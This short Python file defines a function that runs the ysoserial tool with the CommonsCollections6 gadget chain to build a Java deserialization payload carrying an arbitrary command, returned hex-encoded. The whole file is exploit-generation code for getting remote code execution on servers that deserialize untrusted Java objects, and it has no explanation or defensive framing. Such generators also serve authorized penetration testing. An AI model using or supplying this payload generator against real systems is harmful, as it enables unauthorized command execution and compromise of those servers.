import subprocess

def generate(command):
    chain = "CommonsCollections6"
    payload = subprocess.check_output(["ysoserial", chain, command])
    payload = payload.hex()
    return payload
